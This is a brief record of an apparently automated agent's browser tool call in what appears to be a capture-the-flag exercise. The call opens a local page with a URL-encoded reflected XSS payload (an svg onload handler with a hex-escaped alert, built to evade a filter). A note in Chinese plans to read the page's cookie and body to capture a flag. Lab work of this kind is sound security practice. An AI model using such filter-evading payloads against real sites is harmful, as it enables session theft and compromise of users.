# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 加载完成后弹窗延迟触发; 随后 wait 2s 并 eval 读取 title/cookie/body 捕获 XSSDONE 与 flag","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":15,"url":"http://127.0.0.1:32863/page?name=%3Csvg%20onload%3DsetTimeout%28function%28%29%7Bwindow%5B%27%5Cx61lert%27%5D%28%27XSS%27%29%7D%2C500%29%3E"},"identifier":"open_delayed_alert_payload"}
```

